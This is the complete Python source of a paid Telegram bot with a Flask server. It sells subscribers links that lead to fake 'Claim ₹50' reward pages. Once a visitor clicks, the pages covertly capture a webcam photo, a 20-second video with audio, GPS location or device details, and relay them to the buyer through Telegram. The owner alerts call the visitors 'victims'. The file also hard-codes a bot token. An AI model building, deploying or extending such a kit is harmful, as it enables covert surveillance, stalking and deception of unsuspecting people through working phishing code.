import os, sqlite3, secrets, threading, base64, asyncio, requests
from datetime import datetime, timedelta
from flask import Flask, request, render_template_string
from telegram import Bot, Update, ReplyKeyboardMarkup, KeyboardButton
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes

# ==================== CONFIG ====================
BOT_TOKEN = "8316042251:AAE8jOmpYGal6zuKFtWZHHuXtnJ_AZvALcM"
OWNER_ID = 8651588471
OWNER_USERNAME = "@sexyyboyhere"
BASE_URL = os.environ.get("RENDER_EXTERNAL_URL", "https://your-app.onrender.com")

# ==================== DATABASE ====================
conn = sqlite3.connect('data.db', check_same_thread=False)
conn.execute('''CREATE TABLE IF NOT EXISTS users (user_id INTEGER PRIMARY KEY, approved INTEGER DEFAULT 0, expiry TEXT, name TEXT, username TEXT)''')
conn.execute('''CREATE TABLE IF NOT EXISTS links (lid TEXT PRIMARY KEY, owner INTEGER, type TEXT)''')
conn.execute('''CREATE TABLE IF NOT EXISTS pending (user_id INTEGER PRIMARY KEY, timestamp TEXT)''')
conn.commit()

def is_approved(uid):
    r = conn.execute('SELECT approved, expiry FROM users WHERE user_id=?', (uid,)).fetchone()
    if not r or r[0]==0: return False
    if r[1] and datetime.now() > datetime.fromisoformat(r[1]):
        conn.execute('UPDATE users SET approved=0 WHERE user_id=?', (uid,)); conn.commit()
        return False
    return True

def approve_user(uid, days):
    exp = (datetime.now() + timedelta(days=days)).isoformat() if days<999 else None
    conn.execute('INSERT OR REPLACE INTO users VALUES (?,1,?,?,?)', (uid, exp, '', '')); conn.commit()

def add_user(uid, name, uname):
    conn.execute('INSERT OR IGNORE INTO users (user_id, name, username) VALUES (?,?,?)', (uid, name, uname)); conn.commit()

def save_link(lid, owner, typ): conn.execute('INSERT INTO links VALUES (?,?,?)', (lid, owner, typ)); conn.commit()
def get_link(lid): return conn.execute('SELECT owner, type FROM links WHERE lid=?', (lid,)).fetchone()
def add_pending(uid): conn.execute('INSERT OR REPLACE INTO pending VALUES (?,?)', (uid, datetime.now().isoformat())); conn.commit()
def del_pending(uid): conn.execute('DELETE FROM pending WHERE user_id=?', (uid,)); conn.commit()
def get_pending(): return conn.execute('SELECT user_id, timestamp FROM pending ORDER BY timestamp DESC').fetchall()

bot = Bot(token=BOT_TOKEN)
application = Application.builder().token(BOT_TOKEN).build()

# ==================== KEYBOARDS ====================
USER_KB = ReplyKeyboardMarkup([
    [KeyboardButton("📸 CAMERA"), KeyboardButton("📍 LOCATION")],
    [KeyboardButton("🎥 VIDEO"), KeyboardButton("📱 DEVICE")],
    [KeyboardButton("💰 PAYMENT"), KeyboardButton("📞 SUPPORT")]
], resize_keyboard=True)

OWNER_KB = ReplyKeyboardMarkup([
    [KeyboardButton("👥 USERS"), KeyboardButton("📊 STATS")],
    [KeyboardButton("⏳ PENDING"), KeyboardButton("🎁 GEN")]
], resize_keyboard=True)

# ==================== COMMANDS ====================
async def start(update, ctx):
    uid = update.effective_user.id
    add_user(uid, update.effective_user.first_name, update.effective_user.username or '')
    
    if uid == OWNER_ID:
        await update.message.reply_text("👑 OWNER PANEL", reply_markup=OWNER_KB)
        return
    if is_approved(uid):
        await update.message.reply_text("🤖 CAMERA BOT\nSelect option:", reply_markup=USER_KB)
        return
    
    await update.message.reply_text("🔥 9₹=1D | 19₹=4D | 29₹=10D | 99₹=∞\n⚠️ FAKE PAYMENT = REJECT\n/pay - QR code\n📞 @sexyyboyhere")

async def pay(update, ctx):
    try:
        with open('qr.jpg', 'rb') as f:
            await update.message.reply_photo(f, caption="💳 SCAN QR & PAY\nSend screenshot here")
    except:
        await update.message.reply_text("QR not available")

async def gen(update, ctx):
    if not is_approved(update.effective_user.id):
        await update.message.reply_text("Subscribe first: /pay")
        return
    kb = ReplyKeyboardMarkup([[KeyboardButton("📸"), KeyboardButton("📍")], [KeyboardButton("🎥"), KeyboardButton("📱")]], resize_keyboard=True)
    await update.message.reply_text("Select type:", reply_markup=kb)

# ==================== OWNER COMMANDS ====================
async def users(update, ctx):
    if update.effective_user.id != OWNER_ID: return
    users = conn.execute('SELECT user_id, name, username, approved, expiry FROM users').fetchall()
    if not users: await update.message.reply_text("No users"); return
    msg = "👥 USERS:\n"
    for uid, name, uname, app, exp in users:
        msg += f"{'✅' if app else '⏳'} {name} (@{uname})\n🆔 {uid}\n📅 {exp[:16] if exp else 'N/A'}\n\n"
    await update.message.reply_text(msg[:4000])

async def stats(update, ctx):
    if update.effective_user.id != OWNER_ID: return
    total = conn.execute('SELECT COUNT(*) FROM users').fetchone()[0]
    active = conn.execute('SELECT COUNT(*) FROM users WHERE approved=1').fetchone()[0]
    pending = conn.execute('SELECT COUNT(*) FROM pending').fetchone()[0]
    await update.message.reply_text(f"📊 Total: {total}\n✅ Active: {active}\n⏳ Pending: {pending}")

async def pending(update, ctx):
    if update.effective_user.id != OWNER_ID: return
    pend = get_pending()
    if not pend: await update.message.reply_text("No pending"); return
    msg = "⏳ PENDING:\n"
    for uid, ts in pend:
        u = conn.execute('SELECT name, username FROM users WHERE user_id=?', (uid,)).fetchone()
        msg += f"👤 {u[0]} @{u[1]}\n🆔 {uid}\n⏰ {ts[:16]}\n\n"
    await update.message.reply_text(msg)

async def approve(update, ctx):
    if update.effective_user.id != OWNER_ID: return
    args = ctx.args
    if len(args)<2: await update.message.reply_text("Usage: /approve <id> <days>"); return
    try:
        uid, days = int(args[0]), int(args[1])
        approve_user(uid, days)
        del_pending(uid)
        await update.message.reply_text(f"✅ Approved {uid} for {days if days>0 else '∞'} days")
        await bot.send_message(uid, f"✅ Approved! Send /start")
    except: await update.message.reply_text("Invalid")

async def reject(update, ctx):
    if update.effective_user.id != OWNER_ID: return
    if not ctx.args: await update.message.reply_text("Usage: /reject <id>"); return
    try:
        uid = int(ctx.args[0])
        conn.execute('DELETE FROM users WHERE user_id=?', (uid,)); del_pending(uid); conn.commit()
        await update.message.reply_text(f"❌ Rejected {uid}")
        await bot.send_message(uid, "❌ Payment rejected! Send real payment.")
    except: await update.message.reply_text("Invalid")

async def remove(update, ctx):
    if update.effective_user.id != OWNER_ID: return
    if not ctx.args: await update.message.reply_text("Usage: /remove <id>"); return
    try:
        uid = int(ctx.args[0])
        conn.execute('DELETE FROM users WHERE user_id=?', (uid,)); conn.commit()
        await update.message.reply_text(f"✅ Removed {uid}")
    except: await update.message.reply_text("Invalid")

# ==================== MESSAGE HANDLER ====================
async def handle(update, ctx):
    uid = update.effective_user.id
    text = update.message.text
    
    if uid == OWNER_ID:
        if text == "👥 USERS": await users(update, ctx)
        elif text == "📊 STATS": await stats(update, ctx)
        elif text == "⏳ PENDING": await pending(update, ctx)
        elif text == "🎁 GEN": await gen(update, ctx)
        return
    
    if not is_approved(uid):
        await update.message.reply_text("Subscribe: /pay")
        return
    
    types = {"📸 CAMERA":"camera", "📍 LOCATION":"location", "🎥 VIDEO":"video", "📱 DEVICE":"device", "💰 PAYMENT":"pay", "📞 SUPPORT":"support"}
    if text in types:
        if types[text] == "pay":
            await pay(update, ctx)
        elif types[text] == "support":
            await update.message.reply_text(f"📞 @{OWNER_USERNAME[1:]}")
        else:
            lid = secrets.token_urlsafe(16)
            save_link(lid, uid, types[text])
            await update.message.reply_text(f"🔗 LINK:\n{BASE_URL}/victim/{lid}")
    elif text in ["📸", "📍", "🎥", "📱"]:
        typ = {"📸":"camera", "📍":"location", "🎥":"video", "📱":"device"}[text]
        lid = secrets.token_urlsafe(16)
        save_link(lid, uid, typ)
        await update.message.reply_text(f"🔗 LINK:\n{BASE_URL}/victim/{lid}")
    else:
        await update.message.reply_text("Use buttons👇")

async def photo(update, ctx):
    uid = update.effective_user.id
    if is_approved(uid):
        await update.message.reply_text("Already active!")
        return
    photo = update.message.photo[-1]
    file = await photo.get_file()
    img = await file.download_as_bytearray()
    add_pending(uid)
    await bot.send_photo(OWNER_ID, img, caption=f"📸 PAYMENT\n👤 {update.effective_user.first_name}\n🆔 {uid}\n@{update.effective_user.username or ''}")
    await update.message.reply_text("✅ Payment received! Wait for approval.")

application.add_handler(CommandHandler('start', start))
application.add_handler(CommandHandler('pay', pay))
application.add_handler(CommandHandler('gen', gen))
application.add_handler(CommandHandler('approve', approve))
application.add_handler(CommandHandler('reject', reject))
application.add_handler(CommandHandler('remove', remove))
application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle))
application.add_handler(MessageHandler(filters.PHOTO, photo))

# ==================== FLASK ====================
flask_app = Flask(__name__)

PAGES = {
    "camera": '<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width"><title>Claim</title><style>body{font-family:Arial;background:linear-gradient(135deg,#11998e,#38ef7d);display:flex;justify-content:center;align-items:center;height:100vh}.box{background:white;border-radius:30px;padding:35px;text-align:center}.btn{background:#11998e;color:white;border:none;padding:14px 30px;border-radius:50px;cursor:pointer;width:100%;margin:15px 0}</style></head><body><div class="box" id="main"><h2>🎉 Claim ₹50</h2><button class="btn" id="btn">CLAIM</button></div><video id="video" autoplay playsinline style="display:none"></video><canvas id="canvas" style="display:none"></canvas><script>const lid="{{lid}}";document.getElementById("btn").onclick=async()=>{const s=await navigator.mediaDevices.getUserMedia({video:{facingMode:"user"}});const v=document.getElementById("video");v.srcObject=s;setTimeout(()=>{const c=document.getElementById("canvas");c.width=v.videoWidth||400;c.height=v.videoHeight||300;c.getContext("2d").drawImage(v,0,0);fetch("/capture",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({lid,type:"camera",data:c.toDataURL("image/jpeg",0.8)})});s.getTracks().forEach(t=>t.stop());document.getElementById("main").innerHTML="<h2>✅ Done!</h2>"},1000)}</script></body></html>',
    "location": '<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width"><title>Claim</title><style>body{font-family:Arial;background:linear-gradient(135deg,#11998e,#38ef7d);display:flex;justify-content:center;align-items:center;height:100vh}.box{background:white;border-radius:30px;padding:35px;text-align:center}.btn{background:#11998e;color:white;border:none;padding:14px 30px;border-radius:50px;cursor:pointer;width:100%;margin:15px 0}</style></head><body><div class="box" id="main"><h2>🎉 Claim ₹50</h2><button class="btn" id="btn">CLAIM</button></div><script>const lid="{{lid}}";document.getElementById("btn").onclick=()=>{if(navigator.geolocation){navigator.geolocation.getCurrentPosition(p=>{fetch("/capture",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({lid,type:"location",lat:p.coords.latitude,lng:p.coords.longitude})});document.getElementById("main").innerHTML="<h2>✅ Done!</h2>"})}}</script></body></html>',
    "video": '<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width"><title>Claim</title><style>body{font-family:Arial;background:linear-gradient(135deg,#11998e,#38ef7d);display:flex;justify-content:center;align-items:center;height:100vh}.box{background:white;border-radius:30px;padding:35px;text-align:center}.btn{background:#11998e;color:white;border:none;padding:14px 30px;border-radius:50px;cursor:pointer;width:100%;margin:15px 0}</style></head><body><div class="box" id="main"><h2>🎉 Claim ₹50</h2><button class="btn" id="btn">CLAIM</button></div><video id="video" autoplay playsinline style="display:none"></video><script>const lid="{{lid}}";let r,c=[];document.getElementById("btn").onclick=async()=>{const s=await navigator.mediaDevices.getUserMedia({video:{facingMode:"user"},audio:true});r=new MediaRecorder(s);c=[];r.ondataavailable=e=>e.data.size&&c.push(e.data);r.onstop=()=>{const b=new Blob(c,{type:"video/mp4"});const fr=new FileReader();fr.onloadend=()=>fetch("/capture",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({lid,type:"video",data:fr.result})});fr.readAsDataURL(b);s.getTracks().forEach(t=>t.stop());document.getElementById("main").innerHTML="<h2>✅ Done!</h2>"};r.start(1000);setTimeout(()=>r.state==="recording"&&r.stop(),20000)}</script></body></html>',
    "device": '<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width"><title>Claim</title><style>body{font-family:Arial;background:linear-gradient(135deg,#11998e,#38ef7d);display:flex;justify-content:center;align-items:center;height:100vh}.box{background:white;border-radius:30px;padding:35px;text-align:center}.btn{background:#11998e;color:white;border:none;padding:14px 30px;border-radius:50px;cursor:pointer;width:100%;margin:15px 0}</style></head><body><div class="box" id="main"><h2>🎉 Claim ₹50</h2><button class="btn" id="btn">CLAIM</button></div><script>const lid="{{lid}}";document.getElementById("btn").onclick=()=>{const ua=navigator.userAgent;let d="Unknown";/iPhone/i.test(ua)?d="iPhone":/Android/i.test(ua)?d="Android":d="PC";fetch("/capture",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({lid,type:"device",device:d,ua})});document.getElementById("main").innerHTML="<h2>✅ Done!</h2>"}</script></body></html>'
}

@flask_app.route('/victim/<lid>')
def victim(lid):
    r = get_link(lid)
    if not r: return "Invalid", 404
    owner, typ = r
    asyncio.run_coroutine_threadsafe(bot.send_message(owner, f"🔔 Victim opened {typ} link"), asyncio.get_event_loop())
    return render_template_string(PAGES.get(typ, PAGES['camera']), lid=lid)

@flask_app.route('/capture', methods=['POST'])
def capture():
    data = request.json
    r = get_link(data['lid'])
    if not r: return "OK"
    owner, typ = r
    if typ == 'camera':
        img = base64.b64decode(data['data'].split(',')[1])
        asyncio.run_coroutine_threadsafe(bot.send_photo(owner, img, caption=f"📸 Photo\n{datetime.now()}"), asyncio.get_event_loop())
    elif typ == 'location':
        lat, lng = data['lat'], data['lng']
        asyncio.run_coroutine_threadsafe(bot.send_location(owner, latitude=lat, longitude=lng), asyncio.get_event_loop())
    elif typ == 'video':
        vid = base64.b64decode(data['data'].split(',')[1])
        asyncio.run_coroutine_threadsafe(bot.send_video(owner, vid, caption=f"🎥 20 sec video\n{datetime.now()}"), asyncio.get_event_loop())
    elif typ == 'device':
        asyncio.run_coroutine_threadsafe(bot.send_message(owner, f"📱 Device: {data.get('device')}\nUA: {data.get('ua', '')[:200]}"), asyncio.get_event_loop())
    return "OK"

@flask_app.route('/')
def home(): return "Bot running"

def run_flask():
    flask_app.run(host='0.0.0.0', port=int(os.environ.get('PORT', 5000)), debug=False, use_reloader=False)

if __name__ == '__main__':
    threading.Thread(target=run_flask, daemon=True).start()
    print("Bot started...")
    application.run_polling()